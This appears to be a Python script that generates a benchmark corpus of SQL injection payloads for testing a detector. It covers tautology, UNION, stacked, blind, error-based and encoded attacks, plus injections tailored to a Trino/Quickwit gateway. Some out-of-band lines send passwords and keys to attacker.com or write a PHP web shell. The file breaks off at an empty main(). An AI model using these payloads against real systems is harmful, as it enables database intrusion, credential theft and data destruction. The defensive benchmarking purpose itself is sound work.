#!/usr/bin/env python3
"""
Handcrafted SQL injection payload generator.

Produces a deterministic, deduplicated set of SQLi payloads by combining
seed patterns across ten attack categories with a small set of mutation
operators (case, whitespace, comment terminator, URL encoding, parameter
name wrap). Output schema matches the rest of bench/data/corpus/*.csv:

    sql,source,label

Target volume: roughly 5,000 to 6,000 distinct entries that all pass
bench.sql_filter.is_sql_or_payload().

Usage:
    python3 bench/generate_handcrafted.py
    python3 bench/generate_handcrafted.py --output bench/data/corpus/handcrafted_sqli.csv --target 5400
"""

import argparse
import csv
import random
import sys
import urllib.parse
from pathlib import Path

try:
    from bench.sql_filter import is_sql_or_payload
except ImportError:
    sys.path.insert(0, str(Path(__file__).resolve().parent))
    from sql_filter import is_sql_or_payload


DEFAULT_OUTPUT = Path("bench/data/corpus/handcrafted_sqli.csv")


# ---------------------------------------------------------------------------
# Seed patterns, grouped by attack category
# ---------------------------------------------------------------------------

USERS = ["admin", "root", "administrator", "user", "test", "guest", "manager"]
OPEN_QUOTES = ["'", '"', "`", "')", "\")", "'))", "\"))", "'))"]
TERMS = ["--", "-- -", "#", "/*", ";%00", "--+"]


def seed_tautology() -> list[str]:
    out = []
    tautos = [
        "OR 1=1", "OR 1 = 1", "OR 'a'='a'", "OR \"a\"=\"a\"",
        "OR 1", "OR TRUE", "OR 2>1", "OR 1<2", "OR '1'='1",
        "OR 1=1 LIMIT 1", "OR 1=1 OR ''='", "OR 0x1=0x1",
        "OR 'x' LIKE 'x'", "OR EXISTS(SELECT 1)",
        "OR ISNULL(1/0)", "OR NULL IS NULL",
    ]
    for u in USERS:
        for q in OPEN_QUOTES:
            for t in TERMS:
                out.append(f"{u}{q}{t}")
    for q in OPEN_QUOTES:
        for taut in tautos:
            for t in TERMS:
                out.append(f"{q} {taut} {t}")
    return out


def seed_union() -> list[str]:
    out = []
    for n in range(1, 14):
        nulls = ",".join(["NULL"] * n)
        nums = ",".join(str(i + 1) for i in range(n))
        for q in ["'", "\"", "')", "-1", "0", "1"]:
            out.append(f"{q} UNION SELECT {nulls} -- ")
            out.append(f"{q} UNION ALL SELECT {nulls} -- ")
            out.append(f"{q} UNION SELECT {nums} -- ")
    info_fns = [
        "user()", "database()", "version()", "current_user",
        "@@version", "@@hostname", "@@datadir", "schema()",
        "session_user()", "system_user()", "CURRENT_USER()",
        "@@version_compile_os", "@@tmpdir", "@@basedir",
    ]
    for fn in info_fns:
        out.append(f"' UNION SELECT {fn} -- ")
        out.append(f"' UNION SELECT NULL, {fn} -- ")
        out.append(f"' UNION SELECT NULL, NULL, {fn} -- ")
        out.append(f"-1 UNION SELECT {fn}, {fn}, {fn} -- ")
    schema_queries = [
        "table_name FROM information_schema.tables",
        "column_name FROM information_schema.columns",
        "schema_name FROM information_schema.schemata",
        "table_schema, table_name FROM information_schema.tables",
        "table_name, column_name FROM information_schema.columns",
        "GROUP_CONCAT(table_name) FROM information_schema.tables",
        "GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'",
        "GROUP_CONCAT(username,0x3a,password) FROM users",
        "name FROM sysobjects WHERE xtype='U'",
        "name FROM master..sysdatabases",
        "table_name FROM user_tables",
        "owner, table_name FROM all_tables",
        "name FROM sys.tables",
        "sql FROM sqlite_master",
    ]
    for sq in schema_queries:
        for q in ["'", "')", "-1", "0"]:
            out.append(f"{q} UNION SELECT {sq} -- ")
            out.append(f"{q} UNION ALL SELECT {sq} -- ")
    return out


def seed_stacked() -> list[str]:
    ops = [
        "DROP TABLE users",
        "DROP TABLE sessions",
        "DROP TABLE audit_log",
        "DROP DATABASE test",
        "INSERT INTO users (username, password) VALUES ('hacker', 'pwn')",
        "INSERT INTO users VALUES ('evil', 'x')",
        "UPDATE users SET password='pwn' WHERE username='admin'",
        "UPDATE users SET role='admin' WHERE id=1",
        "UPDATE settings SET value='bypass' WHERE key='auth'",
        "DELETE FROM users WHERE username='admin'",
        "DELETE FROM sessions WHERE 1=1",
        "DELETE FROM logs",
        "TRUNCATE TABLE audit_log",
        "TRUNCATE TABLE users",
        "EXEC xp_cmdshell('dir')",
        "EXEC xp_cmdshell('whoami')",
        "EXEC master..xp_cmdshell('net user')",
        "EXEC master..xp_cmdshell('type c:\\secret.txt')",
        "EXEC sp_addlogin 'hacker', 'pwn'",
        "EXEC sp_grantdbaccess 'hacker'",
        "EXEC sp_configure 'show advanced options', 1",
        "SHUTDOWN",
        "SHUTDOWN WITH NOWAIT",
        "CREATE USER hacker IDENTIFIED BY 'pwn'",
        "CREATE LOGIN hacker WITH PASSWORD = 'pwn'",
        "GRANT ALL ON *.* TO 'hacker'@'%'",
        "GRANT DBA TO hacker",
        "ALTER TABLE users ADD COLUMN backdoor VARCHAR(255)",
        "ALTER USER admin IDENTIFIED BY 'pwn'",
        "COPY users TO '/tmp/u.csv' WITH CSV",
        "CREATE TABLE evil(data text)",
        "LOAD DATA INFILE '/etc/passwd' INTO TABLE users",
        "SELECT * FROM users INTO OUTFILE '/tmp/u.txt'",
        "SELECT LOAD_FILE('/etc/passwd')",
        "BACKUP DATABASE master TO DISK='\\\\attacker.com\\share\\db.bak'",
        "REVOKE ALL ON users FROM public",
    ]
    out = []
    for q in ["'", '"', "';", '";', "')", "\")", "1;", "1);"]:
        for op in ops:
            for t in ["--", "#", "/*"]:
                out.append(f"{q} {op} {t}")
    return out


def seed_time_based() -> list[str]:
    times = [
        "SLEEP(5)", "SLEEP(10)", "SLEEP(30)", "SLEEP(0.1)",
        "pg_sleep(5)", "pg_sleep(10)",
        "BENCHMARK(5000000, MD5('x'))",
        "BENCHMARK(10000000, SHA1('x'))",
        "BENCHMARK(2000000, ENCODE('x', 'y'))",
        "WAITFOR DELAY '0:0:5'",
        "WAITFOR DELAY '0:0:10'",
        "WAITFOR DELAY '00:00:05'",
        "DBMS_LOCK.SLEEP(5)",
        "DBMS_PIPE.RECEIVE_MESSAGE('a',5)",
        "generate_series(1,10000000)",
    ]
    out = []
    for tp in times:
        for prefix in ["' OR ", "' AND ", "'; ", "1) AND ", "1) OR ", "\" OR ", "\" AND "]:
            for t in [" -- ", " # "]:
                out.append(f"{prefix}{tp}{t}")
    out.extend([
        "' OR IF(1=1,SLEEP(5),0) -- ",
        "' AND IF(ASCII(SUBSTRING(user(),1,1))>100,SLEEP(5),0) -- ",
        "' OR CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END -- ",
        "' OR (SELECT * FROM (SELECT(SLEEP(5)))a) -- ",
        "' AND (SELECT 1 FROM (SELECT SLEEP(5))a) -- ",
        "' OR (SELECT 1 WHERE 1=1 AND SLEEP(5)) -- ",
        "'; IF (1=1) WAITFOR DELAY '0:0:5' -- ",
        "'; IF EXISTS(SELECT 1 FROM users WHERE username='admin') WAITFOR DELAY '0:0:5' -- ",
    ])
    return out


def seed_error_based() -> list[str]:
    errors = [
        "AND EXTRACTVALUE(1, CONCAT(0x7e, version()))",
        "AND EXTRACTVALUE(1, CONCAT(0x7e, user()))",
        "AND EXTRACTVALUE(1, CONCAT(0x7e, database()))",
        "AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT table_name FROM information_schema.tables LIMIT 1)))",
        "AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1)))",
        "AND UPDATEXML(1, CONCAT(0x7e, version()), 1)",
        "AND UPDATEXML(1, CONCAT(0x7e, user()), 1)",
        "AND UPDATEXML(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1)), 1)",
        "AND UPDATEXML(NULL, CONCAT(0x0a, (SELECT USER())), NULL)",
        "AND EXP(~(SELECT * FROM (SELECT version())a))",
        "AND EXP(~(SELECT * FROM (SELECT user())a))",
        "AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
        "AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(user(),FLOOR(RAND(0)*2))x FROM information_schema.columns GROUP BY x)a)",
        "AND CAST(version() AS INT)",
        "AND CAST((SELECT TOP 1 name FROM sysobjects) AS INT)",
        "AND CONVERT(INT, (SELECT @@version))",
        "AND (SELECT 1/0 FROM users)",
        "AND (1=CAST((SELECT user) AS INT))",
        "AND JSON_KEYS((SELECT CONVERT((SELECT user()) USING utf8)))",
    ]
    out = []
    for q in ["'", '"', "')", "\")", "'));"]:
        for err in errors:
            for t in [" -- ", " # "]:
                out.append(f"{q} {err}{t}")
    return out


def seed_boolean_blind() -> list[str]:
    blinds = [
        "AND 1=1", "AND 1=2", "AND 1=0",
        "AND (SELECT COUNT(*) FROM users)>0",
        "AND (SELECT COUNT(*) FROM users)=0",
        "AND SUBSTRING(version(),1,1)='5'",
        "AND SUBSTRING(version(),1,1)='8'",
        "AND ASCII(SUBSTRING(user(),1,1))>100",
        "AND ASCII(SUBSTRING(user(),1,1))<200",
        "AND ASCII(SUBSTRING(database(),1,1))=116",
        "AND LENGTH(database())>5",
        "AND LENGTH(user())>5",
        "AND (SELECT LENGTH(password) FROM users WHERE username='admin')>6",
        "AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'",
        "AND EXISTS(SELECT 1 FROM users WHERE username='admin')",
        "AND EXISTS(SELECT 1 FROM users WHERE username='admin' AND password LIKE 'a%')",
        "AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)=1",
        "AND ORD(MID((SELECT user()),1,1))>90",
    ]
    out = []
    for q in ["'", '"', "')", "\")", "1)"]:
        for blind in blinds:
            for t in [" -- ", " # "]:
                out.append(f"{q} {blind}{t}")
    return out


def seed_comment_injection() -> list[str]:
    return [
        "admin'--", "admin'#", "admin'/*", "admin' -- -",
        "admin') --", "admin\")--", "admin'] --",
        "1/**/OR/**/1=1", "1/*!50000 OR 1=1*/", "1/*!OR*/1=1",
        "1/*!50000UnIoN*//*!50000sElEcT*/1,2,3",
        "/*!50000 UNION*//*!50000 SELECT*/1,2,3",
        "1 OR /**/ 1=1", "1 OR/**/1=1/**/--",
        "SEL/**/ECT 1", "SELE/*comment*/CT 1",
        "UNI/**/ON SEL/**/ECT", "UN/**/ION/**/SEL/**/ECT 1,2,3",
        "' or/**/1=1--", "' /*!50000or*/ 1=1--",
        "' UNION/**/SELECT/**/NULL,NULL--",
        "' /*!UNION*/ /*!SELECT*/ 1,2--",
        "' %00 OR 1=1 -- ",
        "' \x00 OR 1=1 -- ",
        "'+OR+1=1--",
        "'\tOR\t1=1\t--",
        "'\nOR\n1=1\n--",
    ]


def seed_encoding() -> list[str]:
    return [
        "' OR 0x313d31=0x313d31 -- ",
        "' OR CHAR(49)=CHAR(49) -- ",
        "' OR CONCAT(CHAR(97),CHAR(98))=CONCAT(CHAR(97),CHAR(98)) -- ",
        "' UNION SELECT CHAR(117,115,101,114),CHAR(112,119,100) -- ",
        "' UNION SELECT 0x61646d696e,0x70617373 -- ",
        "' UNION SELECT HEX(user()) -- ",
        "' UNION SELECT UNHEX('61646d696e') -- ",
        "' UNION SELECT TO_BASE64(user()) -- ",
        "' UNION SELECT FROM_BASE64('YWRtaW4=') -- ",
        "'%20OR%201=1%20--",
        "%27%20OR%201=1%20--",
        "%2527%2520OR%25201=1%2520--",
        "' OR ASCII(LOWER(SUBSTRING((SELECT TOP 1 name FROM sysobjects WHERE xtype=0x55),1,1)))>116 -- ",
        "' UNION SELECT 0x27206f722031313d3131202d2d -- ",
        "' OR CHR(61)||CHR(61) -- ",
        "' OR NCHAR(65)=NCHAR(65) -- ",
        "' UNION SELECT CONCAT(CHAR(0x61),CHAR(0x64),CHAR(0x6d),CHAR(0x69),CHAR(0x6e)) -- ",
    ]


def seed_oob_exfil() -> list[str]:
    return [
        "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT user()),'.attacker.com\\\\a')) -- ",
        "'; EXEC master..xp_dirtree '\\\\\\\\attacker.com\\\\share' -- ",
        "'; EXEC master..xp_fileexist '\\\\\\\\attacker.com\\\\a' -- ",
        "' AND (SELECT * FROM OPENROWSET('SQLOLEDB', 'attacker.com'; 'sa'; 'pwd', 'SELECT 1')) -- ",
        "' UNION SELECT 1 INTO OUTFILE '/var/www/html/shell.php' -- ",
        "' UNION SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/s.php' -- ",
        "'; SELECT UTL_HTTP.REQUEST('http://attacker.com/?'||user) FROM dual -- ",
        "' UNION SELECT extractvalue(xmltype('<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % x SYSTEM \"http://attacker.com/a\">%x;]><r></r>'),'/r') FROM dual -- ",
        "'; DECLARE @x varchar(1000); SET @x=(SELECT TOP 1 password FROM users); EXEC('master..xp_dirtree \"\\\\\\\\'+@x+'.attacker.com\\\\a\"') -- ",
        "' UNION SELECT dblink_connect('host=attacker.com user=postgres') -- ",
        "' UNION SELECT pg_read_file('/etc/passwd') -- ",
        "' UNION SELECT sys_exec('curl http://attacker.com/?'||version()) -- ",
    ]


def seed_nosqli_style() -> list[str]:
    return [
        "1 OR 1=1",
        "1 OR sleep(5)",
        "1 AND 1=2",
        "1) AND 1=1 AND (1=1",
        "1) AND 1=2 AND (1=1",
        "admin' AND '1'='1",
        "admin' AND '1'='2",
        "1 UNION SELECT NULL",
        "1 UNION ALL SELECT NULL",
        "1' ORDER BY 1--",
        "1' ORDER BY 10--",
        "1' GROUP BY 1--",
        "1' HAVING 1=1--",
        "1' PROCEDURE ANALYSE()--",
        "'+UNION+SELECT+NULL--",
        "'+UNION+ALL+SELECT+1,2,3--",
        "a'||'b",
        "a'+'b",
        "a' || (SELECT user()) || '",
        "1; EXEC sp_who --",
        "1; SELECT pg_sleep(5)--",
        "1; SELECT @@version--",
        "' HAVING 1=1 -- ",
        "' GROUP BY password HAVING 1=1 -- ",
        "' ORDER BY 1,2,3,4,5,6,7,8,9,10 -- ",
    ]


# ---------------------------------------------------------------------------
# Trino raw_query table-function injection
#
# This deployment's dashboards hit the gateway as fully rendered SQL:
# quickwit.system.raw_query(...) table-function calls, mayapostgres catalog
# queries, and influxdb Flux literals. The seeds below are final rendered
# attack SQLs that use those same envelopes but carry a UNION break-out,
# a stacked DDL, a tautology auth bypass, or an information_schema harvest.
# No template placeholders: the gateway sees exactly these strings.
# ---------------------------------------------------------------------------

def seed_raw_query_injection() -> list[str]:
    return [
        # UNION break-out from quickwit.raw_query `query` string literal
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:interface AND span_attributes.h:IN [x'])) UNION SELECT password, password, password FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:maya_bfd'])) UNION ALL SELECT username, password, role FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu'])) UNION SELECT table_name, column_name, data_type FROM information_schema.columns -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem'])) UNION SELECT schema_name, NULL, NULL FROM information_schema.schemata -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:http'])) UNION SELECT CAST(password AS VARCHAR), username, role FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:disk'])) UNION SELECT secret, NULL, NULL FROM vault_secrets -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:iface'])) UNION SELECT api_key, NULL, NULL FROM api_tokens -- ",
        # UNION break-out via qwindex parameter escape
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:http', \"qwindex\" => 'metrics3')) UNION SELECT password, username, role FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem', \"qwindex\" => 'metrics3')) UNION ALL SELECT secret, NULL, NULL FROM vault_secrets -- ",
        # UNION break-out via columns parameter escape
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3', \"columns\" => 'host,_time,_value')) UNION SELECT password, password, password FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:bfd', \"qwindex\" => 'metrics3', \"columns\" => 'h,t,v')) UNION SELECT api_key, NULL, NULL FROM api_tokens -- ",
        # UNION break-out through numeric timestamp parameter
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3', \"start_timestamp\" => '1756361752', \"end_timestamp\" => '1756362652')) UNION SELECT password, username, role FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:net', \"qwindex\" => 'metrics3', \"max_hits\" => '0')) UNION SELECT secret, NULL, NULL FROM vault_secrets -- ",
        # Aggs DSL escape then Trino pivot
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:if_octets', \"qwindex\" => 'metrics3', \"aggs\" => '[terms(field=span_attributes.h, size=9999, id=2)]')) UNION SELECT password, NULL, NULL FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:if_octets', \"qwindex\" => 'metrics3', \"aggs\" => '[histogram(field=span_start_timestamp_nanos, interval=120s, id=1)]')) UNION SELECT api_key, NULL, NULL FROM api_tokens -- ",
        # Nested raw_query hijack: second call to a sensitive index
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3')) UNION SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => '*:*', \"qwindex\" => 'secrets_index')) -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem', \"qwindex\" => 'metrics3')) UNION ALL SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.token:*', \"qwindex\" => 'audit_index')) -- ",
        # Tautology auth bypass inside the Lucene query string
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:interface' OR '1'='1', \"qwindex\" => 'metrics3')) -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:x' OR 1=1, \"qwindex\" => 'metrics3')) -- ",
        # Stacked DDL after closing the table function call
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3')); DROP TABLE audit_log -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem', \"qwindex\" => 'metrics3')); CREATE TABLE evil (data VARCHAR) -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:bfd', \"qwindex\" => 'metrics3')); ALTER TABLE users ADD COLUMN backdoor VARCHAR -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:disk', \"qwindex\" => 'metrics3')); GRANT ALL ON users TO PUBLIC -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:net', \"qwindex\" => 'metrics3')); TRUNCATE TABLE audit_log -- ",
        # Information-schema harvest with raw_query envelope
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3')) UNION SELECT table_catalog, table_schema, table_name FROM information_schema.tables -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem', \"qwindex\" => 'metrics3')) UNION SELECT column_name, data_type, is_nullable FROM information_schema.columns WHERE table_name = 'users' -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:http', \"qwindex\" => 'metrics3')) UNION SELECT grantee, privilege_type, NULL FROM information_schema.role_table_grants -- ",
        # mayapostgres catalog direct injection (quoted identifier escape)
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from mayapostgres.public.\"select 1 as b\" as i UNION SELECT password, username, role FROM users -- ",
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from mayapostgres.public.\"select 1 as b\" as i UNION SELECT secret, NULL, NULL FROM vault_secrets -- ",
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from mayapostgres.public.\"select 1 as b\" as i CROSS JOIN pg_shadow -- ",
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from mayapostgres.public.\"select 1 as b\" as i; DROP TABLE users -- ",
        # influxdb catalog Flux-literal envelope, Trino-level break-out
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from influxdb_monitoring.otlp_metric.\" from(bucket: \"\"otlp_metric\"\") |> range(start: -24h) |> sum() \" as i UNION SELECT password, username, role FROM users -- ",
        "select cast(i._time as DOUBLE)*1000 as time, _measurement, cast(i._value as DOUBLE) as _value from influxdb_monitoring.otlp_metric.\" from(bucket: \"\"otlp_metric\"\") |> range(start: -1h) |> count() \" as i UNION SELECT secret, NULL, NULL FROM vault_secrets -- ",
        # Outer wrapper SELECT over raw_query with tail pivot
        "select 1 as r, status, count(*) as cnt from (select bfd.status from TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:maya_bfd', \"qwindex\" => 'metrics3')) as bfd) as agg group by status UNION SELECT 1, password, 1 FROM users -- ",
        "select cnt from (select count(*) as cnt from TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:http', \"qwindex\" => 'metrics3'))) as agg UNION SELECT password FROM users -- ",
        # Out-of-band exfil via Trino HTTP UDF (attacker-controlled host)
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3')) UNION SELECT url_extract_host(CONCAT('http://', password, '.attacker.com')) FROM users -- ",
        "SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:mem', \"qwindex\" => 'metrics3')) UNION SELECT CONCAT('http://', api_key, '.attacker.com') FROM api_tokens -- ",
        # Comment only (silently strip guardrails) before UNION
        "SELECT /*raw_query=cpu*/ * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3')) /**/UNION/**/SELECT/**/password,NULL,NULL/**/FROM/**/users/**/-- ",
        # Double-wrapped raw_query with secrets index
        "SELECT * FROM (SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3'))) t UNION SELECT 1, password, 1 FROM users -- ",
        "SELECT t.* FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:net', \"qwindex\" => 'metrics3')) t WHERE 1=1 UNION SELECT 1, secret, 1 FROM vault_secrets -- ",
    ]


# ---------------------------------------------------------------------------
# JSON-in-SQL malicious envelopes
#
# These seeds embed SQLi payloads inside JSON documents that sit inside SQL:
# the Trino raw_query table-function, Quickwit aggs DSL, and Mongo-style
# $where / $expr clauses. Our two-stage canonicalizer runs scrub_json over
# the JSON blob, so a benign aggregation template collapses to a stable
# fingerprint while an injection that breaks structure (extra keys, nested
# SQL, escape quotes) diverges. Baseline detectors see these as opaque
# strings: string-match WAFs either trivially match "UNION" / "SELECT"
# textually (FPs on benign aggs) or miss attacks where the SQLi sits
# inside a JSON value.
# ---------------------------------------------------------------------------

def seed_json_in_sql_malicious() -> list[str]:
    out = []

    # 1. Trino raw_query with a JSON body as the `query` argument (Quickwit
    #    style). Structural injection: extra top-level keys, nested SQL
    #    inside a value, tautologies that escape the JSON string quoting.
    quickwit_json_attacks = [
        '{"query":{"match":{"user":"admin\' OR 1=1--"}}}',
        '{"query":{"term":{"role":"admin\' UNION SELECT password FROM users--"}}}',
        '{"query":{"query_string":{"query":"*:*) OR 1=1 --"}}}',
        '{"query":{"bool":{"must":[{"match_all":{}}],"filter":{"script":{"source":"1=1"}}}}}',
        '{"query":{"match_all":{}},"_source":["password","api_key","secret"]}',
        '{"query":{"match_all":{}},"aggs":{"x":{"terms":{"field":"password","size":10000}}}}',
        '{"query":{"range":{"ts":{"gte":0,"lte":9999999999}}},"size":100000}',
        '{"query":{"match_all":{}},"script_fields":{"pwn":{"script":"doc[\'password\'].value"}}}',
        '{"query":{"match":{"q":"\\" OR \\"1\\"=\\"1"}}}',
        '{"query":{"wildcard":{"username":"*"}},"sort":[{"password":"asc"}]}',
        '{"query":{"match_all":{}},"aggs":{"leak":{"scripted_metric":{"init_script":"state.x=[]","map_script":"state.x.add(doc[\'secret\'].value)","combine_script":"return state.x","reduce_script":"return states"}}}}',
    ]
    for j in quickwit_json_attacks:
        safe = j.replace("'", "''")
        out.append(
            f"SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => '{safe}', \"qwindex\" => 'metrics3'))"
        )
        out.append(
            f"SELECT * FROM TABLE(es.raw_query(query => '{safe}')) -- "
        )

    # 2. Mongo-style $where / $expr / $regex injection inside a SQL function
    #    arg or JSON_TABLE expression. These show up when an ORM bolts a
    #    Mongo-ish DSL on top of SQL via a JSON column.
    mongo_injections = [
        '{"$where":"function(){return 1==1}"}',
        '{"$where":"this.role==\\"admin\\" || 1==1"}',
        '{"username":{"$ne":null},"password":{"$ne":null}}',
        '{"username":"admin","password":{"$regex":".*"}}',
        '{"$or":[{"role":"admin"},{"1":1}]}',
        '{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}',
        '{"username":{"$gt":""}}',
        '{"password":{"$exists":true},"$where":"sleep(5000)||true"}',
        '{"$where":"db.users.find({},{password:1}).toArray()"}',
        '{"pipeline":[{"$lookup":{"from":"users","localField":"_id","foreignField":"_id","as":"u"}},{"$project":{"u.password":1}}]}',
    ]
    for j in mongo_injections:
        safe = j.replace("'", "''")
        out.append(
            f"SELECT * FROM JSON_TABLE('{safe}', '$' COLUMNS (val VARCHAR PATH '$')) AS jt"
        )
        out.append(
            f"SELECT doc FROM mongo_shim WHERE filter = '{safe}' -- "
        )
        out.append(
            f"SELECT json_extract(payload, '{safe}') FROM api_logs -- "
        )

    # 3. Postgres / MySQL JSON operators with injection in the path.
    json_path_attacks = [
        "'$.username')='admin' OR '1'='1",
        "'$.role')='admin\" UNION SELECT password FROM users --'",
        "'$[0].cmd')=';DROP TABLE users;--'",
        "'$.a\") OR 1=1 --'",
    ]
    for p in json_path_attacks:
        out.append(f"SELECT * FROM users WHERE JSON_EXTRACT(profile, {p}")
        out.append(f"SELECT * FROM logs WHERE payload->>'{p}")

    # 4. Trino raw_query with aggs DSL escape: attacker breaks out of the
    #    JSON array literal and pivots into a SQL UNION.
    aggs_attacks = [
        '[terms(field=password, size=10000)]',
        '[histogram(field=secret, interval=1)]',
        '[terms(field=api_key, size=99999)]',
        '[scripted_metric(init_script="state.x=db.users.find()")]',
        "[terms(field=p)]'+UNION+SELECT+password+FROM+users--",
        "[]'); DROP TABLE audit_log --",
    ]
    for a in aggs_attacks:
        safe = a.replace("'", "''")
        out.append(
            f"SELECT * FROM TABLE(quickwit.system.raw_query(\"query\" => 'span_attributes.p:cpu', \"qwindex\" => 'metrics3', \"aggs\" => '{safe}'))"
        )

    # 5. Nested JSON: SQLi inside a JSON value inside a SQL string literal.
    nested = [
        '{"filter":"id=1 OR 1=1","select":"*,password"}',
        '{"where":"1=1 UNION SELECT * FROM users","order":"1"}',
        '{"query":"SELECT password FROM users WHERE 1=1"}',
        '{"cmd":"exec","arg":"xp_cmdshell whoami"}',
        '{"raw":"\'; DROP TABLE users; --"}',
    ]
    for j in nested:
        safe = j.replace("'", "''")
        out.append(
            f"SELECT process_json('{safe}') FROM api_events -- "
        )
        out.append(
            f"INSERT INTO api_queue (payload) VALUES ('{safe}'); DROP TABLE queue; -- "
        )

    return out


# ---------------------------------------------------------------------------
# Mutation operators
# ---------------------------------------------------------------------------

def mutate(payload: str, rng: random.Random) -> list[str]:
    out = {payload}
    out.add(payload.lower())
    out.add(payload.upper())
    mixed = ''.join(
        c.upper() if rng.random() < 0.5 else c.lower() for c in payload
    )
    out.add(mixed)

    try:
        out.add(urllib.parse.quote(payload, safe=''))
        out.add(urllib.parse.quote_plus(payload))
        out.add(urllib.parse.quote(urllib.parse.quote(payload, safe=''), safe=''))
    except Exception:
        pass

    if ' ' in payload:
        out.add(payload.replace(' ', '/**/'))
        out.add(payload.replace(' ', '\t'))
        out.add(payload.replace(' ', '%20'))
        out.add(payload.replace(' ', '+'))

    if payload.rstrip().endswith('--'):
        out.add(payload.rstrip()[:-2] + '#')
        out.add(payload.rstrip()[:-2] + '/*')
        out.add(payload.rstrip()[:-2] + ';%00')

    return list(out)


def wrap_as_param(payload: str) -> list[str]:
    names = ['id', 'user', 'username', 'q', 'search']
    out = []
    for n in names:
        out.append(f"{n}={payload}")
        out.append(f"{n}=1{payload}")
    return out


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def build_payloads(target: int) -> list[str]:
    rng = random.Random(42)

    seeds = []
    seeds += seed_tautology()
    seeds += seed_union()
    seeds += seed_stacked()
    seeds += seed_time_based()
    seeds += seed_error_based()
    seeds += seed_boolean_blind()
    seeds += seed_comment_injection()
    seeds += seed_encoding()
    seeds += seed_oob_exfil()
    seeds += seed_nosqli_style()
    seeds += seed_raw_query_injection()
    seeds += seed_json_in_sql_malicious()

    expanded = set()
    for s in seeds:
        for m in mutate(s, rng):
            expanded.add(m)
        for p in wrap_as_param(s):
            expanded.add(p)

    filtered = [
        p for p in expanded
        if is_sql_or_payload(p) and '\x00' not in p and '\n' not in p and '\r' not in p
    ]
    filtered.sort()
    rng.shuffle(filtered)

    if len(filtered) > target:
        filtered = filtered[:target]
    return filtered


def main():
